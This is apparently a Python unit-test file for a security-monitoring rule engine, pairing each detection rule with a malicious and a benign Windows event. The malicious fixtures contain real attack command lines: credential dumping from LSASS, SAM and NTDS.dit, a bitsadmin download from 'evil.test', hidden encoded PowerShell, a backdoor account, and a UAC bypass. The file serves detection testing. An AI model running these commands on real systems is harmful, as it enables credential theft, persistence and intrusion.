"""Unit tests: every rule fires on a minimal malicious event and stays quiet on a
look-alike benign event. These run in CI without downloading any dataset."""

import pytest

from soclab.engine import load_rules, run_rules
from soclab.store import EventStore

SYSMON = "Microsoft-Windows-Sysmon/Operational"


def proc(image, cmd, parent="C:\\Windows\\explorer.exe"):
    return {"Channel": SYSMON, "EventID": 1, "Image": image, "CommandLine": cmd, "ParentImage": parent}


CASES = {
    "LSASS Memory Dump via comsvcs.dll MiniDump": (
        proc("C:\\Windows\\System32\\rundll32.exe", "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\t\\l.dmp full"),
        proc("C:\\Windows\\System32\\rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL"),
    ),
    "Suspicious Process Access to LSASS": (
        {"Channel": SYSMON, "EventID": 10, "SourceImage": "C:\\Users\\a\\tool.exe", "TargetImage": "C:\\Windows\\system32\\lsass.exe", "GrantedAccess": "0x1fffff"},
        {"Channel": SYSMON, "EventID": 10, "SourceImage": "C:\\Windows\\system32\\svchost.exe", "TargetImage": "C:\\Windows\\system32\\lsass.exe", "GrantedAccess": "0x1000"},
    ),
    "SAM or SYSTEM Hive Export from the Command Line": (
        proc("C:\\Windows\\System32\\esentutl.exe", "esentutl.exe /y /vss C:/windows/system32/config/SAM /d C:\\x\\SAM"),
        proc("C:\\Windows\\System32\\reg.exe", "reg.exe save HKCU\\Software\\App app.hiv"),
    ),
    "NTDS.dit Extraction with ntdsutil": (
        proc("C:\\Windows\\System32\\ntdsutil.exe", 'ntdsutil "ac i ntds" "ifm" "create full C:\\temp\\x" q q'),
        proc("C:\\Windows\\System32\\ntdsutil.exe", 'ntdsutil "metadata cleanup" q'),
    ),
    "Mshta Executing Inline Script or Spawning a Shell": (
        proc("C:\\Windows\\System32\\mshta.exe", 'mshta vbscript:Execute("CreateObject(""Wscript.Shell"").Run ""calc"":close")'),
        proc("C:\\Windows\\System32\\mshta.exe", "mshta.exe C:\\Program Files\\Vendor\\setup.hta"),
    ),
    "File Download with Bitsadmin": (
        proc("C:\\Windows\\System32\\bitsadmin.exe", "bitsadmin /transfer job /download https://evil.test/a.exe C:\\a.exe"),
        proc("C:\\Windows\\System32\\bitsadmin.exe", "bitsadmin /list /allusers"),
    ),
    "Inbound Firewall Allow Rule Added with Netsh": (
        proc("C:\\Windows\\System32\\netsh.exe", 'netsh advfirewall firewall add rule name="x" action=allow dir=in localport=4444 protocol=TCP'),
        proc("C:\\Windows\\System32\\netsh.exe", "netsh advfirewall firewall show rule name=all"),
    ),
    "Scheduled Task Created to Run PowerShell or a Script Host": (
        proc("C:\\Windows\\System32\\schtasks.exe", 'schtasks /Create /SC DAILY /TN t /TR "powershell -w hidden -c iex x"'),
        proc("C:\\Windows\\System32\\schtasks.exe", "schtasks /query /fo LIST"),
    ),
    "Scheduled Task Created (Security 4698)": (
        {"Channel": "Security", "EventID": 4698, "TaskName": "\\t"},
        {"Channel": "Security", "EventID": 4699, "TaskName": "\\t"},
    ),
    "Run Key Value Set by a Script Host or Shell": (
        {"Channel": SYSMON, "EventID": 13, "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         "TargetObject": "HKU\\S-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater"},
        {"Channel": SYSMON, "EventID": 13, "Image": "C:\\Program Files\\Vendor\\agent.exe",
         "TargetObject": "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Agent"},
    ),
    "UAC Bypass via ms-settings Handler (fodhelper / computerdefaults)": (
        {"Channel": SYSMON, "EventID": 13, "Image": "C:\\x\\powershell.exe",
         "TargetObject": "HKU\\S-1_Classes\\ms-settings\\Shell\\Open\\command\\(Default)"},
        {"Channel": SYSMON, "EventID": 13, "Image": "C:\\x\\explorer.exe",
         "TargetObject": "HKU\\S-1_Classes\\http\\Shell\\Open\\command\\(Default)"},
    ),
    "Auto-Elevated fodhelper Spawning a Shell": (
        proc("C:\\Windows\\System32\\cmd.exe", "cmd.exe", parent="C:\\Windows\\System32\\fodhelper.exe"),
        proc("C:\\Windows\\System32\\cmd.exe", "cmd.exe", parent="C:\\Windows\\explorer.exe"),
    ),
    "Local Administrators Group Enumeration with Net": (
        proc("C:\\Windows\\System32\\net.exe", "net localgroup Administrators"),
        proc("C:\\Windows\\System32\\net.exe", "net use Z: \\\\srv\\share"),
    ),
    "Local User Account Created with Net": (
        proc("C:\\Windows\\System32\\net1.exe", "net1 user /add backdoor P@ss"),
        proc("C:\\Windows\\System32\\net.exe", "net user alice"),
    ),
    "User Account Created (Security 4720)": (
        {"Channel": "Security", "EventID": 4720, "TargetUserName": "backdoor"},
        {"Channel": "Security", "EventID": 4722, "TargetUserName": "alice"},
    ),
    "Remote Process Creation with WMIC": (
        proc("C:\\Windows\\System32\\wbem\\WMIC.exe", 'wmic /node:WS6 process call create "net user /add x y"'),
        proc("C:\\Windows\\System32\\wbem\\WMIC.exe", "wmic os get caption"),
    ),
    "Hidden PowerShell with an Encoded Command": (
        proc("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell -NoP -NonI -W Hidden -enc SQBFAFgA"),
        proc("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell -File C:\\scripts\\backup.ps1"),
    ),
}


@pytest.fixture(scope="module")
def rules():
    return {r.title: r for r in load_rules()}


def test_every_rule_has_a_test_case(rules):
    assert set(rules) == set(CASES)


def test_every_rule_maps_to_attack(rules):
    for r in rules.values():
        assert r.techniques, f"{r.title} has no ATT&CK technique tag"


@pytest.mark.parametrize("title", sorted(CASES))
def test_rule_fires_on_malicious_event(rules, title):
    store = EventStore()
    store.add_events("t", [CASES[title][0]])
    assert len(run_rules(store, [rules[title]])) == 1


@pytest.mark.parametrize("title", sorted(CASES))
def test_rule_quiet_on_benign_lookalike(rules, title):
    store = EventStore()
    store.add_events("t", [CASES[title][1]])
    assert run_rules(store, [rules[title]]) == []


def test_wrong_channel_does_not_match(rules):
    event = proc("C:\\Windows\\System32\\rundll32.exe", "rundll32 comsvcs.dll MiniDump 1 x full")
    event["Channel"] = "Application"
    store = EventStore()
    store.add_events("t", [event])
    assert run_rules(store, [rules["LSASS Memory Dump via comsvcs.dll MiniDump"]]) == []
